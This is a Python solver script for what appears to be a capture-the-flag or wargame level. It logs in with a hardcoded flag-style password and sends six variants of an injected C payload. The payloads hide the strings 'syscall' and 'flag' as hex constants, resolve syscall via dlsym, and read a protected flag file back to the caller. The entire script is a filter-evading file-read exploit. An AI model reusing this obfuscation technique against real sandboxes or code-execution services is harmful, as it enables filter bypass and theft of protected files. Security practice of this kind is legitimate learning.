#!/usr/bin/env python3
from probe_chain import FLAG_RE, run_payload

USER = "level4"
PASSWORD = "FLAG-BE79t326XS03122r5A4206tv395P64WB"
PORT = 10257


def variants():
    path = "/home/level4/aaaaatxt"
    yield "relative-nested", 'char*p=strdup("aaaaatxtAAAAAAAAAAAAAAAAAAAAAAAAAAAA");*(long*)(p+9)=0x006c6c6163797373;long(*c)()=dlsym(0,p+9);*(int*)p=0x67616c66;*(p+4)=46;*(p+8)=0;c(1,1,p,c(0,c(2,p,0),p,45));'
    yield "relative", 'char*p=strdup("aaaaatxtAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA");*(long*)(p+9)=0x006c6c6163797373;long(*c)()=dlsym(0,p+9);*(int*)p=0x67616c66;*(p+4)=46;*(p+8)=0;long f=c(2,p,0),n=c(0,f,p,45);c(1,1,p,n);'
    yield "nodlsym-decl", f'char*strdup();char*p=strdup("{path}AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA");*(long*)(p+22)=0x006c6c6163797373;long(*c)()=dlsym(0,p+22);*(int*)(p+13)=0x67616c66;*(p+17)=46;*(p+21)=0;long f=c(2,p,0),n=c(0,f,p,63);c(1,1,p,n);'
    yield "shortbuf", f'char*strdup();long dlsym();char*p=strdup("{path}AAAAAAAAAAAAAAAAAAAAAAAAAAAAAA");*(long*)(p+22)=0x006c6c6163797373;long(*c)()=dlsym(0,p+22);*(int*)(p+13)=0x67616c66;*(p+17)=46;*(p+21)=0;long f=c(2,p,0),n=c(0,f,p,55);c(1,1,p,n);'
    yield "nodecl", f'char*p=strdup("{path}AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA");*(long*)(p+22)=0x006c6c6163797373;long(*c)()=dlsym(0,p+22);*(int*)(p+13)=0x67616c66;*(p+17)=46;*(p+21)=0;long f=c(2,p,0),n=c(0,f,p,63);c(1,1,p,n);'
    yield "nodeclshort", f'char*p=strdup("{path}AAAAAAAAAAAAAAAAAAAAAAAAAAAAAA");*(long*)(p+22)=0x006c6c6163797373;long(*c)()=dlsym(0,p+22);*(int*)(p+13)=0x67616c66;*(p+17)=46;*(p+21)=0;long f=c(2,p,0),n=c(0,f,p,55);c(1,1,p,n);'


def main():
    for name, src in variants():
        print("=====", name, "len", len(src), "=====")
        out = run_payload(USER, PASSWORD, PORT, src, wait=2.0)
        print(out)
        fs = FLAG_RE.findall(out)
        print("FLAGS", fs)
        if fs:
            break


if __name__ == "__main__":
    main()
